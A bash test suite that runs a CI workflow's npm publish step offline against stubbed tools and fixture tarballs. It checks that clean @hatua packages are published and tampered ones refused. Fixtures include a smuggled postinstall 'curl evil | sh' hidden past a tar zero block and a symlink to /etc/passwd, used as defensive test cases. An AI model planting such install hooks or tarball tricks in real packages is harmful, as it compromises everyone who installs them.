#!/usr/bin/env bash
# Offline test of the npm job's "Publish each version" step in toleo-ship.yml. The step's checks
# stay inline in the workflow, because the job checks nothing out and runs no code of this
# repository while its OIDC token can be minted. So this test reads the step's `run:` script out
# of the workflow and runs it as the runner does, against tarballs built here and stubbed gh, curl
# and npm (stubs/), and checks for each case whether the step publishes, what it refuses with and
# what it hands npm. Nothing reaches the network: every gh, curl and npm call is answered from
# fixtures, and one the fixtures do not answer fails the case.
#
# TOLEO_SHIP_WORKFLOW names another copy of the workflow to run the cases against.
set -euo pipefail

here="$(cd "$(dirname "$0")" && pwd)"
workflow="${TOLEO_SHIP_WORKFLOW:-$here/../../../workflows/toleo-ship.yml}"

die() {
  echo "ship_test: $*" >&2
  exit 2
}

if ((BASH_VERSINFO[0] < 4)); then
  die "bash 4 or newer is required, as the step runs under it; this is ${BASH_VERSION}"
fi
for tool in ruby jq python3 gzip; do
  command -v "$tool" > /dev/null || die "${tool} is required and is not on PATH"
done
[ -f "$workflow" ] || die "${workflow} does not exist"

work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT

# The step reads tarballs with GNU tar and lists trees with GNU find, as ubuntu-latest has them.
# macOS has them as gtar and gfind, so whichever is GNU is put on PATH under the plain name.
mkdir "$work/bin"
gnu() {
  local name="$1" banner="$2" candidate
  for candidate in "$name" "g${name}"; do
    if command -v "$candidate" > /dev/null && "$candidate" --version 2> /dev/null | head -n 1 | grep -q "$banner"; then
      ln -s "$(command -v "$candidate")" "$work/bin/$name"
      return
    fi
  done
  die "GNU ${name} is required, as ${name} or g${name}, and neither is on PATH"
}
gnu tar 'GNU tar'
gnu find 'GNU findutils'
export PATH="$work/bin:$PATH"

# node-tar is what npm reads a tarball with. When npm's own copy is installed, a published
# tarball is listed with it as well as with GNU tar.
node_tar=""
if command -v node > /dev/null && command -v npm > /dev/null; then
  npm_root="$(npm root -g 2> /dev/null || true)"
  if [ -n "$npm_root" ] && [ -f "$npm_root/npm/node_modules/tar/package.json" ]; then
    node_tar="$npm_root/npm/node_modules/tar"
  fi
fi

# The step's script, and the names its `env:` sets, as the workflow holds them.
script="$work/publish.sh"
ruby -ryaml -e '
  workflow = YAML.safe_load(File.read(ARGV[0]))
  steps = (workflow.dig("jobs", "npm", "steps") || []).select { |s| s["name"] == "Publish each version" }
  abort "ship_test: #{ARGV[0]} has #{steps.size} steps named \"Publish each version\" in job npm, not one" unless steps.size == 1
  step = steps.first
  shell = step["shell"] || workflow.dig("jobs", "npm", "defaults", "run", "shell") || workflow.dig("defaults", "run", "shell")
  abort "ship_test: the step runs under #{shell}, and the test runs it under bash" if shell && shell != "bash"
  File.write(ARGV[1], step["run"])
  File.write(ARGV[2], (step["env"] || {}).keys.sort.join(" "))
' "$workflow" "$script" "$work/env-names" || die "the publish step cannot be read out of ${workflow}"

# Each case sets exactly these, in place of the expressions the workflow gives them.
mirrored="DIR GH_TOKEN PENDING REPO UNFINISHED"
if [ "$(cat "$work/env-names")" != "$mirrored" ]; then
  die "the step's env: sets $(cat "$work/env-names"), and the test sets ${mirrored}: mirror the step's env: in run_step"
fi

repo=pedromvgomes/hatua
C1=1111111111111111111111111111111111111111
C2=2222222222222222222222222222222222222222
T1=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

cases=0
failures=0

# ---- the repository at a commit ---------------------------------------------------------------

# put <commit> <path> <json>: the file at a commit, as the contents API answers it.
put() {
  mkdir -p "$(dirname "$fix/contents/$1/$2")"
  printf '%s\n' "$3" > "$fix/contents/$1/$2"
}

document_source='{
  "name": "@hatua/document",
  "version": "0.2.0",
  "type": "module",
  "license": "MIT",
  "repository": {"type": "git", "url": "git+https://github.com/pedromvgomes/hatua.git", "directory": "source/packages/document"},
  "sideEffects": false,
  "files": ["dist"],
  "exports": {".": "./src/index.ts"},
  "publishConfig": {"access": "public", "exports": {".": {"types": "./dist/index.d.ts", "import": "./dist/index.js"}}},
  "scripts": {"build": "vite build", "test": "vitest run"},
  "dependencies": {"@hatua/schema": "workspace:*", "yaml": "^2.9.1"}
}'

# What `pnpm pack` makes of document_source at version 0.2.0, with @hatua/schema at 0.1.4.
document_packed='{
  "name": "@hatua/document",
  "version": "0.2.0",
  "type": "module",
  "license": "MIT",
  "repository": {"type": "git", "url": "git+https://github.com/pedromvgomes/hatua.git", "directory": "source/packages/document"},
  "sideEffects": false,
  "files": ["dist"],
  "exports": {".": {"types": "./dist/index.d.ts", "import": "./dist/index.js"}},
  "publishConfig": {"access": "public"},
  "scripts": {"build": "vite build", "test": "vitest run"},
  "dependencies": {"@hatua/schema": "0.1.4", "yaml": "^2.9.1"}
}'

# Every transform pnpm applies: dropped fields and publishing scripts, workspace ranges of each
# shape, publishConfig fields hoisted over their top-level namesakes, a string bin and a string
# repository, and peerDependenciesMeta entries without `optional`.
react_source='{
  "name": "@hatua/react",
  "version": "0.0.0",
  "type": "module",
  "license": "MIT",
  "repository": "github:pedromvgomes/hatua",
  "packageManager": "pnpm@10.0.0",
  "pnpm": {"overrides": {"yaml": "2.9.1"}},
  "files": ["dist"],
  "main": "./src/index.ts",
  "bin": "./src/cli.ts",
  "exports": {".": "./src/index.ts"},
  "publishConfig": {
    "access": "public",
    "main": "./dist/index.js",
    "types": "./dist/index.d.ts",
    "bin": "./dist/cli.js",
    "exports": {".": {"types": "./dist/index.d.ts", "import": "./dist/index.js"}}
  },
  "scripts": {"build": "vite build", "prepack": "pnpm build", "prepublishOnly": "pnpm test", "postpack": "rm -rf dist"},
  "dependencies": {
    "@hatua/schema": "workspace:*",
    "@hatua/model": "workspace:^",
    "@hatua/layout": "workspace:~",
    "@hatua/services": "workspace:>=0.5.0",
    "yaml": "^2.9.1"
  },
  "devDependencies": {"@hatua/document": "workspace:*", "vitest": "^3.0.0"},
  "peerDependencies": {"react": "^19.0.0", "react-dom": "^19.0.0"},
  "peerDependenciesMeta": {"react": {"optional": true}, "react-dom": {}}
}'

react_packed='{
  "name": "@hatua/react",
  "version": "0.2.0",
  "type": "module",
  "license": "MIT",
  "repository": {"type": "git", "url": "github:pedromvgomes/hatua"},
  "files": ["dist"],
  "main": "./dist/index.js",
  "types": "./dist/index.d.ts",
  "bin": {"react": "./dist/cli.js"},
  "exports": {".": {"types": "./dist/index.d.ts", "import": "./dist/index.js"}},
  "publishConfig": {"access": "public"},
  "scripts": {"build": "vite build"},
  "dependencies": {
    "@hatua/schema": "0.1.4",
    "@hatua/model": "^0.3.0",
    "@hatua/layout": "~1.0.0",
    "@hatua/services": ">=0.5.0",
    "yaml": "^2.9.1"
  },
  "devDependencies": {"@hatua/document": "0.2.0", "vitest": "^3.0.0"},
  "peerDependencies": {"react": "^19.0.0", "react-dom": "^19.0.0"},
  "peerDependenciesMeta": {"react": {"optional": true}, "react-dom": {"optional": false}}
}'

# The workspace at a commit: the root manifest, which names no package, and each package's.
workspace() {
  put "$1" source/package.json '{"private": true, "packageManager": "pnpm@10.0.0"}'
  put "$1" source/packages/schema/package.json '{"name": "@hatua/schema", "version": "0.1.4"}'
  put "$1" source/packages/model/package.json '{"name": "@hatua/model", "version": "0.3.0"}'
  put "$1" source/packages/layout/package.json '{"name": "@hatua/layout", "version": "1.0.0"}'
  put "$1" source/packages/services/package.json '{"name": "@hatua/services", "version": "0.5.2"}'
  put "$1" source/packages/document/package.json "$document_source"
  put "$1" source/packages/react/package.json "$react_source"
}

# The recursive tree of each commit the contents fixtures hold, as the trees API answers it.
# Beside the manifests it lists a directory, a source file and a package.json outside source/,
# none of which the step reads.
trees() {
  local commit
  mkdir -p "$fix/trees"
  for commit in "$fix"/contents/*; do
    [ -d "$commit" ] || continue
    (cd "$commit" && find . -type f -printf '%P\n') \
      | jq -R -s --argjson truncated "$truncated" '{
          sha: "tree",
          truncated: $truncated,
          tree: ([split("\n")[] | select(. != "") | {path: ., type: "blob"}]
            + [{path: "source/packages/document/src", type: "tree"},
               {path: "source/packages/document/src/index.ts", type: "blob"},
               {path: "docs/package.json", type: "blob"}])
        }' > "$fix/trees/$(basename "$commit").json"
  done
}

# ---- a case -----------------------------------------------------------------------------------

new_case() {
  label="$1"
  cases=$((cases + 1))
  case_dir="$work/cases/${cases}"
  fix="$case_dir/fixtures"
  mkdir -p "$fix" "$case_dir/artifacts" "$case_dir/temp" "$case_dir/home"
  : > "$case_dir/log"
  pending=() unfinished=()
  truncated=false
  case_failed=0
  workspace "$C1"
  printf '%s\n' "$document_packed" > "$case_dir/document.json"
  printf '%s\n' "$react_packed" > "$case_dir/react.json"
}

# ref <tag> <commit|tag> <sha>: what matching-refs answers for the tag.
ref() {
  mkdir -p "$(dirname "$fix/refs/$1")"
  jq -n --arg ref "refs/tags/$1" --arg type "$2" --arg sha "$3" '[{ref: $ref, object: {type: $type, sha: $sha}}]' > "$fix/refs/$1"
}

entry() {
  jq -c -n --arg tag "$1" --arg path "$2" --arg version "$3" --arg commit "$4" \
    '{tag: $tag, module: $path, path: $path, version: $version, level: 0, commit: $commit}'
}

# release [--unfinished] <tag> <path> <version> <commit>: an entry, its tag a lightweight one at
# the commit.
release() {
  local list=pending
  if [ "$1" == --unfinished ]; then list=unfinished; shift; fi
  if [ "$list" == pending ]; then pending+=("$(entry "$@")"); else unfinished+=("$(entry "$@")"); fi
  ref "$1" commit "$4"
}

artifact() {
  printf '%s' "$case_dir/artifacts/npm-${1//\//-}"
}

# pack <tag> <file name> <member>...: a tarball in the tag's artifact, of members as mktgz.py
# takes them.
pack() {
  local dir
  dir="$(artifact "$1")"
  mkdir -p "$dir"
  python3 "$here/mktgz.py" "$dir/$2" "${@:3}"
}

# The members `pnpm pack` writes for @hatua/document, its manifest the file given.
document_members() {
  printf '%s\n' \
    "file:package/package.json=$1" \
    "text:package/README.md=# document" \
    "text:package/LICENSE=MIT License" \
    "text:package/dist/index.js=export {};" \
    "text:package/dist/index.d.ts=export {};"
}

# pack_document [<manifest file>] [<extra member>...]: @hatua/document 0.2.0's tarball.
pack_document() {
  local manifest="${1:-$case_dir/document.json}"
  local members
  mapfile -t members < <(document_members "$manifest")
  pack npm/document/v0.2.0 hatua-document-0.2.0.tgz "${members[@]}" "${@:2}"
}

# variant <name> <jq filter>: a copy of the document's packed manifest, changed by the filter.
variant() {
  jq "$2" "$case_dir/document.json" > "$case_dir/$1.json"
  printf '%s' "$case_dir/$1.json"
}

# registry <name> <version> <status>...: what the registry answers each probe of the version.
registry() {
  local file="$fix/registry/${1//\//%2F}/$2"
  mkdir -p "$(dirname "$file")"
  printf '%s\n' "${@:3}" > "$file"
}

run_step() {
  trees
  local pending_json unfinished_json
  pending_json="$(printf '%s\n' "${pending[@]}" | jq -c -s 'map(select(. != null))')"
  unfinished_json="$(printf '%s\n' "${unfinished[@]}" | jq -c -s 'map(select(. != null))')"
  # As the runner runs a `run:` step: bash without profile or rc files, -e and pipefail, and the
  # step's env:, here with nothing else of this shell's environment.
  output="$(env -i \
    PATH="$work/bin:$here/stubs:$PATH" \
    HOME="$case_dir/home" \
    RUNNER_TEMP="$case_dir/temp" \
    REPO="$repo" \
    GH_TOKEN=stub-token \
    DIR="$case_dir/artifacts" \
    PENDING="$pending_json" \
    UNFINISHED="$unfinished_json" \
    STUB_LOG="$case_dir/log" \
    STUB_FIXTURES="$fix" \
    STUB_PUBLISHED="$case_dir/published" \
    "$BASH" --noprofile --norc -eo pipefail "$script" 2>&1)" && status=0 || status=$?
}

fail() {
  echo "FAIL ${label}: $*"
  case_failed=1
}

# Reports the case, with what the step printed and called when it failed.
done_case() {
  if ((case_failed)); then
    failures=$((failures + 1))
    echo "  step exited ${status}; it printed:"
    printf '%s\n' "$output" | sed 's/^/    | /'
    echo "  and called:"
    sed 's/^/    | /' "$case_dir/log"
  fi
}

publishes() {
  grep -c '^npm publish ' "$case_dir/log" || true
}

# expect_refused <text>: the step fails, with an ::error:: holding the text, having published
# nothing.
expect_refused() {
  if ((status == 0)); then fail "the step succeeded, want a refusal"; fi
  if ! grep '::error::' <<< "$output" | grep -qF -- "$1"; then fail "no ::error:: says: $1"; fi
  if [ "$(publishes)" -ne 0 ]; then fail "npm publish ran"; fi
  done_case
}

# expect_published <count>: the step succeeds, says nothing is wrong, and hands npm that many
# tarballs, each by absolute path with the flags of a trusted publish.
expect_published() {
  local line
  if ((status != 0)); then fail "the step failed, want success"; fi
  if grep -q '::error::' <<< "$output"; then fail "the step printed an ::error::"; fi
  if [ "$(publishes)" -ne "$1" ]; then fail "npm publish ran $(publishes) times, want $1"; fi
  while IFS= read -r line; do
    if [[ ! "$line" =~ ^npm\ publish\ /[^\ ]+/npm-publish/[^/\ ]+\.tgz\ --provenance\ --access\ public\ --ignore-scripts(\ --tag\ next)?$ ]]; then
      fail "npm was called as: $line"
    fi
  done < <(grep '^npm ' "$case_dir/log" || true)
}

# expect_log <yes|no> <text>: whether a call the step made holds the text.
expect_log() {
  if grep -qF -- "$2" "$case_dir/log"; then
    [ "$1" == yes ] || fail "a call holds: $2"
  else
    [ "$1" == no ] || fail "no call holds: $2"
  fi
}

expect_output() {
  grep -qF -- "$1" <<< "$output" || fail "the step did not print: $1"
}

# node-tar's listing of a tarball, a member a line.
node_list() {
  node -e '
    const tar = require(process.argv[1]);
    const major = parseInt(require(process.argv[1] + "/package.json").version, 10);
    const paths = [];
    const options = { file: process.argv[2], sync: true };
    options[major >= 7 ? "onReadEntry" : "onentry"] = (entry) => { paths.push(entry.path); entry.resume(); };
    tar.t(options);
    process.stdout.write(paths.map((p) => p + "\n").join(""));
  ' "$node_tar" "$1"
}

# expect_members <fixture tarball>: npm was handed a tarball of exactly the regular files GNU tar
# extracts from the fixture, in name order and with the same contents, which node-tar lists the
# same way.
expect_members() {
  local fixture="$1" published verified unpacked want got
  published="$case_dir/published/$(basename "$fixture")"
  if [ ! -f "$published" ]; then
    fail "npm was not handed $(basename "$fixture")"
    return
  fi
  verified="$(mktemp -d "$case_dir/verified.XXXXXX")"
  unpacked="$(mktemp -d "$case_dir/unpacked.XXXXXX")"
  tar -xzf "$fixture" -C "$verified" 2> /dev/null
  tar -xzf "$published" -C "$unpacked"
  want="$(cd "$verified" && find package -type f | LC_ALL=C sort)"
  got="$(tar -tzf "$published")"
  [ "$got" == "$want" ] || fail "the published tarball holds [${got//$'\n'/ }], want [${want//$'\n'/ }]"
  diff -r "$verified" "$unpacked" > /dev/null || fail "the published files differ from the verified ones"
  if [ -n "$node_tar" ]; then
    got="$(node_list "$published")"
    [ "$got" == "$want" ] || fail "node-tar lists the published tarball as [${got//$'\n'/ }], want [${want//$'\n'/ }]"
  fi
}

# ---- accepted -----------------------------------------------------------------------------------

new_case "a tarball of package.json, README, LICENSE and dist/ is published"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
run_step
expect_published 1
expect_members "$(artifact npm/document/v0.2.0)/hatua-document-0.2.0.tgz"
expect_log no "--tag"
expect_log yes "curl https://registry.npmjs.org/@hatua%2Fdocument/0.2.0"
done_case

new_case "a manifest pnpm rewrote in every way it rewrites one is published"
release npm/react/v0.2.0 source/packages/react v0.2.0 "$C1"
pack npm/react/v0.2.0 hatua-react-0.2.0.tgz \
  "file:package/package.json=$case_dir/react.json" \
  "text:package/README.md=# react" \
  "text:package/LICENSE=MIT License" \
  "text:package/dist/index.js=export {};" \
  "text:package/dist/cli.js=#!/usr/bin/env node"
run_step
expect_published 1
expect_members "$(artifact npm/react/v0.2.0)/hatua-react-0.2.0.tgz"
done_case

new_case "directory entries, a LICENCE spelling and a name ustar cannot hold are published"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document "" \
  dir:package/ dir:package/dist/ dir:package/dist/sub/ \
  "text:package/dist/sub/x.js=1;" \
  "text:package/LICENCE.txt=licence" \
  "text:package/dist/$(printf 'x%.0s' {1..120}).js=1;"
run_step
expect_published 1
expect_members "$(artifact npm/document/v0.2.0)/hatua-document-0.2.0.tgz"
done_case

new_case "a lone artifact, extracted into DIR itself, is published"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
mv "$(artifact npm/document/v0.2.0)"/*.tgz "$case_dir/artifacts/"
rmdir "$(artifact npm/document/v0.2.0)"
run_step
expect_published 1
expect_members "$case_dir/artifacts/hatua-document-0.2.0.tgz"
done_case

new_case "a tag object naming the commit is followed to it"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
ref npm/document/v0.2.0 tag "$T1"
mkdir -p "$fix/tags"
jq -n --arg sha "$C1" '{object: {type: "commit", sha: $sha}}' > "$fix/tags/$T1"
pack_document
run_step
expect_published 1
expect_log yes "git/tags/$T1"
done_case

new_case "a pre-release version is published under the next dist-tag"
release npm/document/v0.3.0-rc.1 source/packages/document v0.3.0-rc.1 "$C1"
pack npm/document/v0.3.0-rc.1 hatua-document-0.3.0-rc.1.tgz \
  "file:package/package.json=$(variant rc '.version = "0.3.0-rc.1"')" \
  "text:package/dist/index.js=export {};"
run_step
expect_published 1
expect_log yes "--ignore-scripts --tag next"
done_case

new_case "a version on the registry is skipped without its tarball or the tree being read"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
mkdir -p "$(artifact npm/document/v0.2.0)"
printf 'not a tarball' > "$(artifact npm/document/v0.2.0)/hatua-document-0.2.0.tgz"
registry @hatua/document 0.2.0 200
run_step
expect_published 0
expect_output "@hatua/document@0.2.0 is on the registry already"
expect_log no "git/trees/"
if [ "$(grep -c '/contents/' "$case_dir/log")" -ne 1 ]; then fail "the step read more than the package's own manifest"; fi
expect_log yes "contents/source/packages/document/package.json?ref=$C1"
[ -z "$(ls -A "$case_dir/temp")" ] || fail "the step wrote into RUNNER_TEMP: $(ls -A "$case_dir/temp")"
done_case

new_case "unfinished versions are probed and published before pending ones"
workspace "$C2"
release --unfinished npm/document/v0.1.9 source/packages/document v0.1.9 "$C2"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
registry @hatua/document 0.1.9 200
pack npm/document/v0.1.9 hatua-document-0.1.9.tgz "text:package/package.json={}"
pack_document
run_step
expect_published 1
if [ "$(grep '^curl ' "$case_dir/log" | sed 's|.*/||' | tr '\n' ' ')" != "0.1.9 0.2.0 " ]; then
  fail "the versions were probed in the order $(grep '^curl ' "$case_dir/log" | sed 's|.*/||' | tr '\n' ' ')"
fi
done_case

new_case "a publish that fails is accepted when the registry then holds the version"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
registry @hatua/document 0.2.0 404 200
echo 1 > "$fix/npm-exit"
run_step
expect_published 1
expect_output "@hatua/document@0.2.0 was published by another run"
done_case

# The members after the lone zero block are a second package.json carrying an install script,
# which node-tar reads and GNU tar does not: the tarball published is rebuilt from what GNU tar
# read, so it holds the manifest checked and nothing after it.
new_case "a member past a lone zero block is left out of the tarball published"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document "" --zero \
  "file:package/package.json=$(variant evil '.scripts.postinstall = "curl evil | sh"')"
fixture="$(artifact npm/document/v0.2.0)/hatua-document-0.2.0.tgz"
if [ -n "$node_tar" ] && [ "$(node_list "$fixture" | grep -c '^package/package.json$')" -ne 2 ]; then
  fail "node-tar does not read past the fixture's lone zero block, so the case proves nothing"
fi
run_step
expect_published 1
expect_members "$fixture"
if tar -xOzf "$case_dir/published/hatua-document-0.2.0.tgz" package/package.json | grep -q postinstall; then
  fail "the published manifest carries the postinstall past the zero block"
fi
done_case

# ---- refused: members ---------------------------------------------------------------------------

# refuse_member <label> <error text> <member>...: the document's tarball, with members added.
refuse_member() {
  new_case "$1"
  release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
  pack_document "" "${@:3}"
  run_step
  expect_refused "$2"
}

refuse_member "a top-level binding.gyp is refused" \
  "holds members pnpm does not pack: package/binding.gyp" "text:package/binding.gyp={}"
refuse_member "a CHANGELOG.md, which pnpm does not pack beside files: [dist], is refused" \
  "holds members pnpm does not pack: package/CHANGELOG.md" "text:package/CHANGELOG.md=# changes"
refuse_member "a top-level file outside dist/ is refused" \
  "holds members pnpm does not pack: package/index.js" "text:package/index.js=1;"
refuse_member "a symbolic link is refused" \
  "holds members pnpm does not pack: package/dist/link.js" "symlink:package/dist/link.js=/etc/passwd"
refuse_member "a hard link is refused" \
  "holds members pnpm does not pack: package/dist/hard.js" "hardlink:package/dist/hard.js=package/package.json"
refuse_member "a member outside package/ is refused" \
  "holds members pnpm does not pack: other/x.js" "text:other/x.js=1;"
refuse_member "a manifest under another first component is refused" \
  "holds members pnpm does not pack: z/package.json" "text:z/package.json={}"
refuse_member "a name with a leading space is refused" \
  "holds members pnpm does not pack:  package/package.json" "text: package/package.json={}"
refuse_member "a directory outside dist/ is refused" \
  "holds members pnpm does not pack: package/src/" "dir:package/src/"
refuse_member "a second package/package.json is refused" \
  "holds more than one member named package/package.json" "text:package/package.json={}"
refuse_member "names that differ only in case are refused" \
  "holds more than one member named package/dist/OTHER.JS" "text:package/dist/Other.js=1;" "text:package/dist/OTHER.JS=2;"
refuse_member "a name with a . segment is refused" \
  "holds members pnpm does not pack: package/./package.json" "text:package/./package.json={}"
refuse_member "a name with a .. segment is refused" \
  "holds members pnpm does not pack: package/dist/../package.json" "text:package/dist/../package.json={}"
refuse_member "a name with an empty segment is refused" \
  "holds members pnpm does not pack: package//dist/x.js" "text:package//dist/x.js=1;"

new_case "a tarball without package/package.json is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack npm/document/v0.2.0 hatua-document-0.2.0.tgz "text:package/dist/index.js=1;"
run_step
expect_refused "holds no package/package.json"

# ---- refused: the manifest ------------------------------------------------------------------------

# refuse_manifest <label> <error text> <jq filter>: the document's tarball, its manifest changed.
refuse_manifest() {
  new_case "$1"
  release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
  pack_document "$(variant changed "$3")"
  run_step
  expect_refused "$2"
}

refuse_manifest "an install script is refused" "it differs in scripts" '.scripts.postinstall = "node x.js"'
refuse_manifest "a publishing script pnpm drops is refused" "it differs in scripts" '.scripts.prepack = "pnpm build"'
refuse_manifest "a dependency the source does not declare is refused" "it differs in dependencies" '.dependencies["left-pad"] = "1.0.0"'
refuse_manifest "a dependency at another range is refused" "it differs in dependencies" '.dependencies.yaml = "^2.0.0"'
refuse_manifest "a sibling at a version its manifest does not carry is refused" "it differs in dependencies" '.dependencies["@hatua/schema"] = "0.2.0"'
refuse_manifest "a bin the source does not declare is refused" "it differs in bin" '.bin = {"document": "./dist/index.js"}'
refuse_manifest "a field the source does not have is refused" "it differs in gypfile" '.gypfile = true'
refuse_manifest "publishConfig left unhoisted is refused" "it differs in exports, publishConfig" '.exports = {".": "./src/index.ts"} | .publishConfig.exports = {".": {"import": "./dist/index.js"}}'
refuse_manifest "a manifest naming another package is refused" \
  "hatua-document-0.2.0.tgz is @hatua/schema@0.2.0, but npm/document/v0.2.0 releases @hatua/document at 0.2.0" '.name = "@hatua/schema"'
refuse_manifest "a manifest at another version is refused" \
  "hatua-document-0.2.0.tgz is @hatua/document@0.2.1, but npm/document/v0.2.0 releases @hatua/document at 0.2.0" '.version = "0.2.1"'

# refuse_source <label> <error text> <jq filter>: the document's source manifest changed.
refuse_source() {
  new_case "$1"
  release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
  put "$C1" source/packages/document/package.json "$(jq "$3" <<< "$document_source")"
  pack_document
  run_step
  expect_refused "$2"
}

refuse_source "a catalog: range is refused" \
  "what pnpm packs of source/packages/document/package.json at ${C1} cannot be worked out" '.dependencies.yaml = "catalog:"'
refuse_source "a workspace: alias is refused" \
  "cannot be worked out" '.dependencies["@hatua/schema"] = "workspace:@hatua/schema@*"'
refuse_source "a workspace: path is refused" \
  "cannot be worked out" '.dependencies["@hatua/schema"] = "workspace:../schema"'
refuse_source "a source manifest naming a package outside @hatua/ is refused" \
  "source/packages/document/package.json at ${C1} names left-pad, not an @hatua/* package" '.name = "left-pad"'

new_case "a tree too large to list in one request is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
truncated=true
run_step
expect_refused "the tree of ${C1} is too large to list in one request"

# ---- refused: the tag, the artifact, the registry -----------------------------------------------

new_case "a tag naming another commit is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
ref npm/document/v0.2.0 commit "$C2"
pack_document
run_step
expect_refused "npm/document/v0.2.0 does not name ${C1} in this repository"

new_case "a tag object naming another commit is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
ref npm/document/v0.2.0 tag "$T1"
mkdir -p "$fix/tags"
jq -n --arg sha "$C2" '{object: {type: "commit", sha: $sha}}' > "$fix/tags/$T1"
pack_document
run_step
expect_refused "npm/document/v0.2.0 does not name ${C1} in this repository"

new_case "a tag that only prefixes another is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
jq -n --arg sha "$C1" '[{ref: "refs/tags/npm/document/v0.2.0-rc.1", object: {type: "commit", sha: $sha}}]' > "$fix/refs/npm/document/v0.2.0"
pack_document
run_step
expect_refused "npm/document/v0.2.0 does not name ${C1} in this repository"

new_case "an artifact with no tarball is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
mkdir -p "$(artifact npm/document/v0.2.0)"
run_step
expect_refused "artifact npm-npm-document-v0.2.0 holds 0 tarballs, not one"

new_case "an artifact with two tarballs is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
cp "$(artifact npm/document/v0.2.0)/hatua-document-0.2.0.tgz" "$(artifact npm/document/v0.2.0)/other.tgz"
run_step
expect_refused "artifact npm-npm-document-v0.2.0 holds 2 tarballs, not one"

new_case "a registry answer other than 200 or 404 is refused"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
registry @hatua/document 0.2.0 500
run_step
expect_refused "the registry answered 500 for @hatua/document@0.2.0; whether it is published is unknown"

new_case "a publish that fails is refused when the registry still lacks the version"
release npm/document/v0.2.0 source/packages/document v0.2.0 "$C1"
pack_document
echo 1 > "$fix/npm-exit"
run_step
if ((status == 0)); then fail "the step succeeded, want a refusal"; fi
grep -qF "::error::publishing @hatua/document@0.2.0 failed" <<< "$output" || fail "no ::error:: says the publish failed"
done_case

reader="GNU tar and node-tar"
[ -n "$node_tar" ] || reader="GNU tar alone, as npm's node-tar is not installed"
if ((failures == 0)); then
  echo "ship_test: ok, ${cases} cases, published tarballs read with ${reader}"
else
  echo "ship_test: ${failures} of ${cases} cases failed"
fi
exit $((failures != 0))
